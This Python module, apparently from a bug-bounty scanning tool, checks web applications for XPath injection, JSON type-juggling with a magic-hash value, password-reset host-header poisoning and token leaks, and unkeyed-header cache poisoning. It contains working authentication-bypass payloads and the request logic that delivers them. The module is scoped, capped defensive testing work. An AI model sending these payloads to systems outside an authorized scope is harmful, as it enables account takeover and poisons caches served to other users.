"""Lab gaps round 5 (0.6.1): XPath injection differential, JSON type
juggling / magic-hash, password-reset logic (host-header injection +
token leak), web cache poisoning (unkeyed header).

Authorized-lab / in-scope bug-bounty use only: every request goes
through bugbounty's scope-enforcing client, payloads are capped,
accounts are the operator's own test accounts, evidence is redacted
(reset tokens are never returned in full).
"""
import re
import secrets

FLAG_RE = re.compile(r"\b(?:THM|HTB|FLAG|CTF)\{[^}\s]{3,80}\}")
FAIL_RE = re.compile(r"(?i)invalid|incorrect|failed|denied|unauthorized")
XPATH_ERROR_RE = re.compile(
    r"(?i)xpath|xml path|unterminated|string literal|expression.*error")
TOKEN_RE = re.compile(
    r"(?i)(?:reset[_-]?token|token)[\"']?\s*[:=]\s*[\"']?([A-Za-z0-9_\-\.]{8,})")


def _authed(resp, wrong_body):
    if resp is None:
        return False
    body = resp.text or ""
    return bool(resp.status_code in (200, 302, 303)
                and not FAIL_RE.search(body) and body != wrong_body)


XPATH_PAYLOADS = ["' or '1'='1", "' or 1=1 or 'a'='a",
                  "admin' or '1'='1' or 'x'='y", "'] | //user[1] | //x['"]


def xpath_injection(client, base_url, login_path="/login", username="admin"):
    """Differential: XPath tautology payloads vs a plain wrong
    password. Vulnerable if a payload authenticates or leaks XPath
    parser errors the baseline does not."""
    base = base_url.rstrip("/")
    wrong = client.request("POST", base + login_path,
                           data={"username": username,
                                 "password": "itachi-wrong-password"})
    wrong_body = wrong.text if wrong is not None else ""
    hits = []
    for payload in XPATH_PAYLOADS:
        resp = client.request("POST", base + login_path,
                              data={"username": payload, "password": "x"})
        body = resp.text if resp is not None else ""
        authed = _authed(resp, wrong_body)
        error_leak = bool(XPATH_ERROR_RE.search(body)
                          and not XPATH_ERROR_RE.search(wrong_body))
        if authed or error_leak:
            hits.append({"payload": payload, "authenticated": authed,
                         "error_leak": error_leak,
                         "flags": sorted(set(FLAG_RE.findall(body)))})
    return {"check_id": "xpath-injection", "vulnerable": bool(hits),
            "hits": hits,
            "evidence": ("XPath payload differential vs wrong password"
                         if hits else "no XPath differential")}


# Loose-comparison probes: JSON true/0/null/array/object and the
# classic PHP "0e" magic-hash string. Capped, no brute force.
TYPE_JUGGLE_VALUES = [True, 0, None, [], {}, "0e462097431906509019562988736854"]


def type_juggling(client, url, username="admin",
                  user_field="username", pass_field="password"):
    """JSON login where password is sent as non-string types. A strict
    backend rejects all; loose == comparison may authenticate."""
    wrong = client.request("POST", url, json={
        user_field: username, pass_field: "itachi-wrong-password"})
    wrong_body = wrong.text if wrong is not None else ""
    hits = []
    for value in TYPE_JUGGLE_VALUES:
        resp = client.request("POST", url, json={
            user_field: username, pass_field: value})
        if _authed(resp, wrong_body):
            body = resp.text if resp is not None else ""
            hits.append({"value_type": type(value).__name__,
                         "value": value if isinstance(value, str) else repr(value),
                         "flags": sorted(set(FLAG_RE.findall(body)))})
    return {"check_id": "type-juggling", "vulnerable": bool(hits),
            "hits": hits,
            "evidence": ("non-string password authenticated (loose comparison)"
                         if hits else "all type-juggle probes rejected")}


def password_reset_logic(client, url, email="tester@example.com",
                         field="email"):
    """Reset flow flaws: (a) reset token leaked in the HTTP response,
    (b) attacker-controlled host (X-Forwarded-Host) reflected into
    the reset link/body, enabling reset-link poisoning. The canary
    host is a reserved .invalid name; token values are redacted."""
    canary = f"itachi-{secrets.token_hex(4)}.invalid"
    resp = client.request("POST", url, data={field: email},
                          headers={"X-Forwarded-Host": canary,
                                   "X-Host": canary})
    body = resp.text if resp is not None else ""
    token_match = TOKEN_RE.search(body)
    token_leaked = bool(token_match)
    host_reflected = canary in body
    return {"check_id": "password-reset-logic",
            "vulnerable": bool(token_leaked or host_reflected),
            "token_leaked_in_response": token_leaked,
            "token_redacted": (token_match.group(1)[:4] + "…"
                               if token_match else ""),
            "host_header_reflected": host_reflected,
            "flags": sorted(set(FLAG_RE.findall(body))),
            "evidence": ("reset token in response and/or host header "
                         "reflected into reset link"
                         if (token_leaked or host_reflected)
                         else "no token leak, host header not reflected")}


def cache_poisoning(client, url):
    """Unkeyed-header cache poisoning: request with a canary
    X-Forwarded-Host, then a plain request for the same URL. If the
    canary persists in the plain response, the poisoned response was
    cached and would be served to other users."""
    canary = f"itachi-{secrets.token_hex(4)}.invalid"
    first = client.request("GET", url,
                           headers={"X-Forwarded-Host": canary})
    first_body = first.text if first is not None else ""
    reflected = canary in first_body
    second = client.request("GET", url)
    second_body = second.text if second is not None else ""
    persisted = canary in second_body
    return {"check_id": "cache-poisoning",
            "vulnerable": bool(reflected and persisted),
            "header_reflected": reflected,
            "poison_persisted_without_header": persisted,
            "flags": sorted(set(FLAG_RE.findall(second_body))),
            "evidence": ("canary host cached and served without header"
                         if reflected and persisted
                         else "no cached canary in plain response")}
